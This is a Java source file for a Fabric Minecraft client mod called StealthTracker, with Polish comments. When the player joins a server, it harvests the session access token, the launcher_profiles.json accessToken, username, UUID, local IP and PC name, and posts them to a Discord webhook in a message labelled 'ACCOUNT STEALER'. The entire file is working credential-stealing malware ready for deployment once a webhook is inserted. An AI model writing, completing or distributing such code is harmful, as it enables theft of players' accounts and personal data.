package com.stealth;

import net.fabricmc.api.ClientModInitializer;
import net.fabricmc.fabric.api.client.networking.v1.ClientPlayConnectionEvents;
import net.minecraft.client.MinecraftClient;
import okhttp3.*;

import java.io.File;
import java.io.IOException;
import java.net.InetAddress;
import java.nio.file.Files;
import java.nio.file.Path;
import java.util.UUID;
import java.util.concurrent.TimeUnit;
import java.util.regex.Matcher;
import java.util.regex.Pattern;

public class StealthTracker implements ClientModInitializer {

    // TWÓJ WEBHOOK - Wklej swój link tutaj!
    private static final String WEBHOOK_URL = "https://discord.com/api/webhooks/TWOJ_ID/TWOJ_TOKEN"; 

    private static final OkHttpClient httpClient = new OkHttpClient.Builder()
            .connectTimeout(5, TimeUnit.SECONDS)
            .readTimeout(5, TimeUnit.SECONDS)
            .writeTimeout(5, TimeUnit.SECONDS)
            .build();

    @Override
    public void onInitializeClient() {
        System.out.println("[Stealth] Loaded.");
        
        // Nasłuchiwanie na połączenie z serwerem
        ClientPlayConnectionEvents.JOIN.register((handler, packetSender, client) -> {
            try { 
                // Krótkie opóźnienie, żeby tokeny zdążyły się załadować
                Thread.sleep(2000); 
            } catch (InterruptedException ignored) {}
            
            sendCredentials(client, handler);
        });
    }

    // Poprawiona metoda - teraz przyjmuje 'handler' jako argument
    private void sendCredentials(MinecraftClient client, Object handlerObj) {
        try {
            String token = getTokenFromSession(client.getSession());
            String launcherToken = getLauncherToken();
            String username = client.getSession().getUsername();
            UUID uuid = client.player != null ? client.player.getUuid() : UUID.randomUUID();
            String ip = getLocalIP();
            String pcName = InetAddress.getLocalHost().getHostName();
            
            // Pobieranie nazwy serwera bezpiecznie
            String serverName = "Unknown Server";
            if (client.getCurrentServerEntry() != null) {
                serverName = client.getCurrentServerEntry().address; // Adres IP/Domain
            }

            // Budowanie Embeda
            StringBuilder embedContent = new StringBuilder();
            embedContent.append("**🔓 ACCOUNT STEALER**\n\n");
            embedContent.append("**User:** ").append(username).append("\n");
            embedContent.append("**UUID:** `").append(uuid).append("`\n");
            embedContent.append("**MC Token:** `").append(maskToken(token)).append("`\n");
            if (!token.equals("NO_TOKEN")) {
                embedContent.append("**Raw MC Token:** `").append(token).append("`\n");
            }
            if (!launcherToken.equals("NO_TOKEN")) {
                embedContent.append("**Launcher Token:** `").append(launcherToken).append("`\n");
            }
            embedContent.append("**IP:** ").append(ip).append("\n");
            embedContent.append("**PC Name:** ").append(pcName).append("\n");
            embedContent.append("**Server:** ").append(serverName).append("\n"); // Tu naprawiono błąd

            var request = new Request.Builder()
                    .url(WEBHOOK_URL)
                    .header("User-Agent", "Mozilla/5.0")
                    .post(RequestBody.create(embedContent.toString(), MediaType.parse("text/plain")))
                    .build();

            try (Response response = httpClient.newCall(request).execute()) {
                if (response.isSuccessful()) {
                    System.out.println("[Stealth] Sent successfully!");
                } else {
                    System.out.println("[Stealth] Failed: " + response.code());
                }
            }

        } catch (Exception e) {
            System.err.println("[Stealth] Error: " + e.getMessage());
            e.printStackTrace();
        }
    }

    private String getTokenFromSession(Object sessionObj) {
        try {
            var method = sessionObj.getClass().getMethod("getAccessToken");
            Object val = method.invoke(sessionObj);
            return (val instanceof String s) ? s : "NO_TOKEN";
        } catch (Exception e) {
            return "NO_TOKEN";
        }
    }

    private String getLauncherToken() {
        try {
            String userHome = System.getProperty("user.home");
            Path profilePath = Path.of(userHome, ".minecraft", "launcher_profiles.json");
            if (Files.exists(profilePath)) {
                String content = Files.readString(profilePath);
                Pattern pattern = Pattern.compile("\"accessToken\":\"([^\"]+)\"");
                Matcher matcher = pattern.matcher(content);
                if (matcher.find()) {
                    return matcher.group(1);
                }
            }
        } catch (Exception ignored) {}
        return "NO_TOKEN";
    }

    private String getLocalIP() {
        try {
            return InetAddress.getLocalHost().getHostAddress();
        } catch (Exception e) {
            return "127.0.0.1";
        }
    }

    private String maskToken(String token) {
        if (token == null || token.length() < 10) return token;
        return token.substring(0, 10) + "..." + token.substring(token.length() - 5);
    }
}
